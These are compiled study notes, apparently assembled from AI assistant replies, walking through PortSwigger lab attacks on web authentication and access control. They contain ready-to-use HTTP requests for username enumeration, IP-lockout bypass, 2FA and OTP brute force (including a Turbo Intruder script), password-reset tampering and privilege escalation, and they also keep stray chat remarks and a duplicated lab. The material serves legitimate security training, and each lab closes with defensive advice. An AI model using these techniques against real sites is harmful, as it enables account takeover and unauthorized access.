### [PS-AUTH-01] Username enumeration via different responses

**Scenario:** The application's login endpoint leaks account existence through distinct authentication error messages—returning `Invalid username` when the account does not exist and `Incorrect password` when the username is valid. Combined with a lack of brute-force protections, this lets you enumerate a valid username first, brute-force its password, and access the target user's account page.

**Solution:**

1. With Burp Suite proxying traffic, browse to the login page and submit an arbitrary invalid username and password to capture a baseline `POST /login` request.
2. In Burp **Proxy > HTTP history**, send the `POST /login` request to **Intruder**, keep `password` static, set a **Sniper** payload position around `username`, and load the candidate usernames list:

```http
POST /login HTTP/1.1
Host: target.web-security-academy.net
Cookie: session=abc123
Content-Type: application/x-www-form-urlencoded

username=§invalid-username§&password=invalid

```

3. Sort the Intruder results by **Length** (or filter out `Invalid username`) to locate the outlier response that returns `Incorrect password`, then record that valid username.
4. Clear the payload position, set the enumerated username statically, place a **Sniper** payload position on `password`, and run the candidate passwords list—the matching password returns a `302` redirect instead of `200`, which you can use to log in and access `/my-account`:

```http
POST /login HTTP/1.1
Host: target.web-security-academy.net
Cookie: session=abc123
Content-Type: application/x-www-form-urlencoded

username=target-user&password=§invalid-password§

```

> **Key Takeaway:** Verbose authentication responses turn login forms into user-enumeration oracles and drastically cut the request volume needed for credential attacks. Return uniform error messages, lengths, and status codes on failed logins, and enforce rate limiting or account-protection controls.

---

### [PS-AUTH-02] Username enumeration via subtly different responses

**Scenario:** The application attempts to prevent username enumeration by returning visually similar error messages for invalid usernames and wrong passwords—for example, differing only by punctuation (`Invalid username or password.` vs. `Invalid username or password`) or a single character/whitespace. Combined with missing brute-force protections, comparing response details in Burp Intruder lets you identify a valid username, brute-force its password, and access the victim's account.

**Solution:**

1. With Burp Suite proxying traffic, submit an arbitrary invalid login to capture a baseline `POST /login` request.
2. In Burp **Proxy > HTTP history**, send the `POST /login` request to **Intruder**, set a **Sniper** payload position around `username`, and load the candidate usernames list:

```http
POST /login HTTP/1.1
Host: target.web-security-academy.net
Cookie: session=abc123
Content-Type: application/x-www-form-urlencoded

username=§invalid-username§&password=invalid

```

3. Use **Settings > Grep - Extract** to capture the error message text (or compare the **Length** column and diff the responses in **Comparer**). Look for the single subtle discrepancy—such as a missing trailing period, extra space, or slight wording change—to identify the valid username.
4. Clear the payload position, set the enumerated username statically, place a **Sniper** payload position on `password`, and run the candidate passwords list—the matching password returns a `302` redirect instead of `200`, which you can use to log in and access `/my-account`:

```http
POST /login HTTP/1.1
Host: target.web-security-academy.net
Cookie: session=abc123
Content-Type: application/x-www-form-urlencoded

username=target-user&password=§invalid-password§

```

> **Key Takeaway:** Cosmetic consistency in authentication errors is not enough if even a single byte, space, or punctuation mark differs between failure branches. Centralize failed-login handling so every invalid attempt returns the exact same template, byte length, and HTTP status code, backed by rate limiting.

---

### [PS-AUTH-03] Username enumeration via response timing

**Scenario:** The application returns identical error messages and status codes for failed logins, but performs a slower operation (such as checking a password hash) only when the username exists. Combined with weak IP-based brute-force protection that trusts the `X-Forwarded-For` header, measuring response times in Burp Intruder lets you identify a valid username, bypass IP blocking, brute-force its password, and access the victim's account.

**Solution:**

1. With Burp Suite proxying traffic, submit an arbitrary invalid login to capture a baseline `POST /login` request.
2. In Burp **Proxy > HTTP history**, send the `POST /login` request to **Intruder**, clear existing payload positions, and add a `X-Forwarded-For` header with a unique value per request to bypass IP-based lockouts.
3. Set the attack type to **Pitchfork**, add payload positions to both the `X-Forwarded-For` header and the `username` parameter, and include a long string in the `password` field to amplify the timing discrepancy:

```http
POST /login HTTP/1.1
Host: target.web-security-academy.net
Cookie: session=abc123
X-Forwarded-For: §1§
Content-Type: application/x-www-form-urlencoded

username=§invalid-username§&password=invalidpasswordthatisverylongtoincreasetimingdifference

```

4. Load a sequential numbers list for the `X-Forwarded-For` payload and the candidate usernames list for `username`. Run the attack, then enable the **Response received** and **Response completed** columns in the results window—the valid username will take noticeably longer to respond than the rest.
5. Keep the `X-Forwarded-For` payload position to maintain the IP-block bypass, set the enumerated username statically, move the second payload position to `password`, and run the attack with the candidate passwords list—the matching password returns a `302` redirect instead of `200`, which you can use to log in and access `/my-account`:

```http
POST /login HTTP/1.1
Host: target.web-security-academy.net
Cookie: session=abc123
X-Forwarded-For: §1§
Content-Type: application/x-www-form-urlencoded

username=target-user&password=§invalid-password§

```

> **Key Takeaway:** Identical error messages are not enough if the backend takes a measurably different amount of time to reject valid versus invalid usernames. Always perform dummy password hashing for non-existent users to keep response times constant, and never trust client-supplied headers like `X-Forwarded-For` for rate-limiting decisions.

---

### [PS-AUTH-04] 2FA simple bypass

**Scenario:** The application prompts for a two-factor verification code after validating the username and password, but already issues a fully authenticated session immediately after the first login factor. Because protected endpoints do not verify whether the 2FA step was actually completed server-side, navigating directly to an authenticated page after submitting the victim's credentials bypasses 2FA entirely.

**Solution:**

1. Log in normally using your own valid credentials (`wiener:peter`) and complete the 2FA prompt using the code from the email client to observe the post-login destination URL (`/my-account`).
2. Log out, then log in using the victim's credentials (`carlos:montoya`). When redirected to the 2FA verification page (`/login2`), do **not** submit a code:

```http
GET /login2 HTTP/1.1
Host: target.web-security-academy.net
Cookie: session=abc123

```

3. Manually change the URL path in your browser address bar from `/login2` to `/my-account` (or send a direct request with the active session cookie in Burp):

```http
GET /my-account HTTP/1.1
Host: target.web-security-academy.net
Cookie: session=abc123

```

4. Because the server never checks a `mfa_verified` state on `/my-account`, the page loads directly with the victim's authenticated session.

> **Key Takeaway:** Never issue a fully privileged session cookie after only the first authentication factor. Use a limited-scope pre-auth session prior to 2FA verification, enforce an explicit server-side `mfa_verified` check via centralized middleware on all protected routes, and upgrade the session only after the second factor succeeds.

---

Here is the summary for **2FA broken logic** formatted in your exact template:

---

### [PS-AUTH-05] 2FA broken logic

**Scenario:** The application does not bind the 2FA verification code to a server-side session or validate that the user submitting the code is the same user who passed the first login factor. Instead, it relies on a client-controlled `verify` cookie to decide whose 2FA code to generate and check. By triggering a code generation for the victim and brute-forcing the 4-digit code with no rate limiting, an attacker can log in as the victim without knowing their password.

**Solution:**

1. Log in normally using your own valid credentials (`wiener:peter`) and intercept the `GET /login2` request. Notice the `verify` cookie controls which user receives the 2FA code:

```http
GET /login2 HTTP/1.1
Host: target.web-security-academy.net
Cookie: verify=wiener; session=abc123

```

2. Log out, then request `GET /login2` again while changing the `verify` cookie from `wiener` to `carlos`. This triggers the server to generate a fresh 4-digit 2FA code for the victim:

```http
GET /login2 HTTP/1.1
Host: target.web-security-academy.net
Cookie: verify=carlos; session=abc123

```

3. Submit a dummy 2FA code on the form and intercept the `POST /login2` request in Burp Suite. Send it to **Intruder**, confirm `verify=carlos` is set, and mark the `mfa-code` parameter as the payload position:

```http
POST /login2 HTTP/1.1
Host: target.web-security-academy.net
Cookie: verify=carlos; session=abc123
Content-Type: application/x-www-form-urlencoded

mfa-code=§1234§

```

4. Configure a **Numbers** payload in Intruder (`0000` to `9999`, step `1`, min/max integer digits `4`) and run the attack. Because there is no brute-force protection, the valid code returns a `302 Found` redirect to `/my-account` (with a new authenticated session cookie for `carlos`). Right-click the `302` response, select **Show response in browser**, and load the URL to access the victim's account.

> **Key Takeaway:** Never rely on client-controlled cookies or parameters (like `verify=username`) to identify the user during 2FA verification. Bind every OTP strictly to the server-side pre-auth session created during password login, enforce strict rate limiting / account lockout / code expiration after failed attempts, and invalidate the code immediately after use or too many guesses.

---

Here is the complete, updated study note for **2FA broken logic** in your exact template—including the **Turbo Intruder** method and the **Burp Community Edition** warning so you have everything in one place:

---

### [PS-AUTH-06] 2FA broken logic

**Scenario:** The application does not bind the 2FA verification code to a server-side session or validate that the user submitting the code is the same user who passed the first login factor. Instead, it relies on a client-controlled `verify` cookie to decide whose 2FA code to generate and check. By triggering code generation for the victim and brute-forcing the 4-digit code with no rate limiting, an attacker can log in as the victim without knowing their password.

**Solution:**

1. Log in normally using your own valid credentials (`wiener:peter`) and intercept the `GET /login2` request. Notice the `verify` cookie controls which user receives the 2FA code:

```http
GET /login2 HTTP/1.1
Host: target.web-security-academy.net
Cookie: verify=wiener; session=abc123

```

2. Log out, then request `GET /login2` again while changing the `verify` cookie from `wiener` to `carlos`. This triggers the server to generate a fresh 4-digit 2FA code for the victim:

```http
GET /login2 HTTP/1.1
Host: target.web-security-academy.net
Cookie: verify=carlos; session=abc123

```

3. Submit a dummy 2FA code on the form and intercept the `POST /login2` request in Burp Suite. **Warning:** Do **not** use standard Intruder in Burp Community Edition—heavy throttling pushes 10,000 requests to **2.5–4+ hours** and often times out the lab. Instead, right-click the request and send it to **Turbo Intruder** (or use `ffuf` / Python).
4. In Turbo Intruder's top request pane, confirm `verify=carlos` is set and replace the `mfa-code` value with `%s`:

```http
POST /login2 HTTP/1.1
Host: target.web-security-academy.net
Cookie: verify=carlos; session=abc123
Content-Type: application/x-www-form-urlencoded

mfa-code=%s

```

5. Use the following Python script in Turbo Intruder to enumerate all zero-padded 4-digit codes (`0000`–`9999`) with modest concurrency so you don't overload the lab server:

```python
def queueRequests(target, wordlists):
    engine = RequestEngine(
        endpoint=target.endpoint,
        concurrentConnections=5,
        requestsPerConnection=100,
        pipeline=False
    )

    for i in range(10000):
        code = str(i).zfill(4)
        engine.queue(target.req, code)

def handleResponse(req, interesting):
    if req.status != 200 or 'Invalid' not in req.response:
        table.add(req)

```

6. Click **Attack**. When the valid code hits, it returns a `302 Found` redirect to `/my-account` (with a new authenticated session cookie for `carlos`). Right-click the `302` response, select **Show response in browser**, and load the URL to access the victim's account.

> **Key Takeaway:** Never rely on client-controlled cookies or parameters (like `verify=username`) to identify the user during 2FA verification. Bind every OTP strictly to the server-side pre-auth session created during password login, enforce strict rate limiting / account lockout / code expiration after failed attempts, and invalidate the code immediately after use or too many guesses.

> **Tooling Note:** For any 10k+ brute-force attack on Burp Community Edition (or eWPTv2), skip standard Intruder and go straight to **Turbo Intruder** (with `concurrentConnections=5`–`10`) or `ffuf`.

---

Here is the summary for **Password reset broken logic** formatted in your exact template:

---

### [PS-AUTH-07] Password reset broken logic

**Scenario:** The application sends a unique password reset token via email, but fails to bind that token to the requesting user's account server-side. When the final password-change `POST` request is submitted, the server trusts a client-supplied `username` parameter in the request body instead of deriving the account from the reset token itself. By requesting a valid reset link for your own account and tampering with the `username` parameter to the victim's username, you can overwrite the victim's password directly.

**Solution:**

1. Go to the login page, click **Forgot password?**, and submit a reset request for your own account (`wiener`). Open the lab **Email client** and click the password reset link you receive.
2. Enter and confirm a new password on the reset form while intercepting traffic in Burp Suite (or locate the request afterward in **Proxy > HTTP history**). Observe the `POST /forgot-password` request containing `temp-forgot-password-token`, `username`, and the new password fields:

```http
POST /forgot-password?temp-forgot-password-token=YOUR-VALID-TOKEN HTTP/1.1
Host: target.web-security-academy.net
Content-Type: application/x-www-form-urlencoded

temp-forgot-password-token=YOUR-VALID-TOKEN&username=wiener&new-password-1=newpass&new-password-2=newpass

```

3. Send the request to **Burp Repeater**, change the `username` parameter in the body from `wiener` to `carlos` (leaving your valid `temp-forgot-password-token` intact), and click **Send**:

```http
POST /forgot-password?temp-forgot-password-token=YOUR-VALID-TOKEN HTTP/1.1
Host: target.web-security-academy.net
Content-Type: application/x-www-form-urlencoded

temp-forgot-password-token=YOUR-VALID-TOKEN&username=carlos&new-password-1=newpass&new-password-2=newpass

```

4. Log in at `/login` using `carlos:newpass` and access Carlos's **My account** page to solve the lab.

Let me know which lab you want next in this series.

> **Key Takeaway:** Never rely on client-controlled parameters (like a hidden `username` field) to decide which account's password to update during a reset flow. Store the mapping between the cryptographically random reset token and the `user_id` exclusively server-side, derive the target account from the token lookup, and invalidate the token immediately after a single use or expiration.

---

Here is the summary for **Password brute-force via password change** formatted in your exact template:

---

### [PS-AUTH-08] Password brute-force via password change

**Scenario:** The main `/login` endpoint enforces brute-force protection by locking out users after a small number of failed attempts, making direct password guessing impractical. However, the **change password** functionality (`/my-account/change-password`) does not enforce the same rate limiting, fails to log the user out after an incorrect current password, and trusts a client-supplied `username` parameter. Worse, if the new password and confirmation password do **not** match, the server still validates the `current-password` field first and returns a different error message (`"New passwords do not match"` instead of `"Current password is incorrect"`), allowing an attacker to brute-force the victim's password cleanly without overwriting it or triggering a lockout.

**Solution:**

1. Log in normally using your own valid credentials (`wiener:peter`) and go to **My account**. Test the **Change password** form with:
* **Wrong** `current-password` + **mismatched** new passwords (`new-password-1` != `new-password-2`) -> Observe the response: `Current password is incorrect` (and notice you stay logged in).
* **Correct** `current-password` (`peter`) + **mismatched** new passwords -> Observe the response: `New passwords do not match`.


2. Find the `POST /my-account/change-password` request in **Proxy > HTTP history** and send it to **Burp Intruder** (or **Turbo Intruder** if using Burp Community Edition to avoid throttling on larger wordlists).
3. In the request body, change `username=wiener` to `username=carlos`, set two deliberately mismatched new passwords, and mark `current-password` as the payload position:

```http
POST /my-account/change-password HTTP/1.1
Host: target.web-security-academy.net
Cookie: session=YOUR-VALID-SESSION
Content-Type: application/x-www-form-urlencoded

username=carlos&current-password=§test§&new-password-1=abc&new-password-2=xyz

```

4. Load the PortSwigger candidate passwords wordlist as the payload and run the attack. Look for the single response whose status/length differs—specifically, the one returning `New passwords do not match` instead of `Current password is incorrect`.
5. That payload is Carlos's current password. Log in at `/login` as `carlos:<found-password>` and access **My account** to solve the lab.

> **Key Takeaway:** Always apply consistent brute-force protections and session invalidation across *every* endpoint that verifies a password—not just `/login`. Never trust a client-supplied `username` parameter on authenticated actions (derive the user strictly from the server-side session), and validate form consistency (such as `new-password-1 == new-password-2`) before performing credential checks.

---

### [PS-AC-09] User role controlled by request parameter

**Scenario:** The application determines user authorization by reading an insecure cookie value (`Admin=false`) rather than verifying roles from a trusted server-side session store. Because the cookie lacks integrity protection and server-side validation, modifying its value lets a low-privileged user escalate privileges to access administrative functions.

**Solution:**

1. Log in with your standard user credentials and navigate to `/my-account` while intercepting traffic in Burp Suite to inspect the `Cookie` header returned or sent by the browser.
2. Identify the client-side flag controlling access privileges (e.g., `Admin=false`).
3. Change the cookie value to `true` in your browser developer tools or intercept the request to `/admin` in Burp Suite and modify the header before forwarding:

```http
GET /admin HTTP/1.1
Host: target.web-security-academy.net
Cookie: session=abc123; Admin=true

```

4. Access the admin panel and perform the required administrative action (such as deleting the target user account) while maintaining the modified cookie.

> **Key Takeaway:** Never rely on client-controlled parameters, cookies, or hidden form fields to make authorization decisions. Always derive user roles and permissions from an authoritative, tamper-proof server-side session or database on every protected request.

---

### [PS-AC-10] User role can be modified in user profile

**Scenario:** The application updates user profile attributes via a request body that trusts client-supplied privilege fields rather than enforcing role immutability server-side. Because role parameters are accepted during profile updates, a standard user can elevate their account to administrator privileges.

**Solution:**

1. Authenticate as a low-privileged user, open `/my-account`, and submit a profile update while capturing the request in Burp Suite.
2. Inspect the JSON or form payload for privilege-related attributes (such as a `roleid` field) and observe how the server responds.
3. Replay or modify the update request to include an elevated role value (such as `roleid: 2`), then forward it to the endpoint:

```http
POST /my-account/change-role HTTP/1.1
Host: target.web-security-academy.net
Cookie: session=abc123
Content-Type: application/json

{"username":"wiener","roleid":2}

```

4. Reload the account view to confirm privilege escalation, browse to `/admin`, and complete the required administrative task (such as removing the target user).

> **Key Takeaway:** Enforce allowlists on writable profile fields and derive authorization roles strictly from server-side state rather than user-submitted payloads.

---

### [PS-AC-11] User ID controlled by request parameter

**Scenario:** The application identifies the target account for sensitive actions using a client-supplied parameter rather than the authenticated session owner. Without server-side ownership checks, an attacker can substitute another user's identifier to access or modify unauthorized data.

**Solution:**

1. Log in with your standard user credentials, open `/my-account`, and inspect the query string or request parameters used when viewing account details.
2. Note the identifier referencing your account (such as `id=wiener`) and verify how the server resolves it.
3. Replay or modify the request in Burp Suite to reference the target user's identifier, then send it to the endpoint:

```http
GET /my-account?id=carlos HTTP/1.1
Host: target.web-security-academy.net
Cookie: session=abc123

```

4. Inspect the response to retrieve the required account information (such as the target user's API key) and submit it to complete the lab.

> **Key Takeaway:** Bind resource access to the authenticated server-side session and enforce strict object-level authorization checks on every request.

---

### [PS-AC-12] User ID controlled by request parameter with data leakage in redirect

**Scenario:** The application binds account lookups to a client-supplied identifier and returns sensitive data in the response body before issuing a `302` redirect to the login page. Because the redirect does not prevent clients or proxies from reading the initial response payload, substituting another user's ID leaks confidential information.

**Solution:**

1. Log in with your standard user credentials, open `/my-account`, and capture the account lookup request in Burp Suite.
2. Modify the `id` parameter to reference the target user, send the request, and observe the `302` redirect alongside the full HTTP response body.
3. Inspect the leaked response content to extract the required value (such as the target user's API key) before following the redirect:

```http
GET /my-account?id=carlos HTTP/1.1
Host: target.web-security-academy.net
Cookie: session=abc123

```

4. Submit the retrieved credential or token to complete the lab.

> **Key Takeaway:** Authorize requests before rendering or serializing sensitive data, and avoid attaching confidential payloads to redirect responses.

---

### [PS-AC-13] User ID controlled by request parameter, with unpredictable user IDs

**Scenario:** The application identifies accounts using opaque identifiers (such as GUIDs or UUIDs) in request parameters while still omitting server-side ownership checks. If a target user's identifier is exposed in public content (such as blog posts or comments), substituting it allows unauthorized access to their account data.

**Solution:**

1. Log in with your standard user credentials, open `/my-account`, and note the opaque identifier associated with your account in the request parameters.
2. Locate content authored by the target user (for example, a post or comment) and inspect its source or links to extract their identifier.
3. Replay or modify the account lookup request in Burp Suite to use the extracted identifier, then send it to the endpoint:

```http
GET /my-account?id=00000000-0000-0000-0000-000000000000 HTTP/1.1
Host: target.web-security-academy.net
Cookie: session=abc123

```

4. Read the returned account details (such as the target user's API key) and submit the value to complete the lab.

> **Key Takeaway:** Treating non-sequential IDs or GUIDs as a substitute for access control fails whenever identifiers leak; enforce session-bound authorization checks on every object lookup.

---

### [PS-AC-14] Method-based access control can be circumvented

**Scenario:** The application enforces authorization checks only for specific HTTP methods (such as `POST`) while failing to restrict alternative verbs (such as `GET` or `HEAD`) on the same endpoint. Because method-level guards are incomplete, invoking an unguarded HTTP method can bypass role enforcement and trigger restricted state changes.

**Solution:**

1. Authenticate as a low-privileged user and trigger a restricted administrative action (such as promoting or demoting a user) while capturing the request in Burp Suite.
2. Observe how the server rejects the request (for example, returning an unauthorized status on `POST`), then send the request to Repeater.
3. Change the HTTP request method to an alternative verb (such as `GET` or `POST`-to-`HEAD` / `X-HTTP-Method-Override` testing conceptually) while preserving the required query or body parameters:

```http
GET /admin-roles?username=wiener&action=upgrade HTTP/1.1
Host: target.web-security-academy.net
Cookie: session=abc123

```

4. Verify that the server processes the authorization change and completes the lab objective.

> **Key Takeaway:** Apply access control checks uniformly across all HTTP methods and routing aliases—never rely on verb-specific filters to protect sensitive endpoints.

---



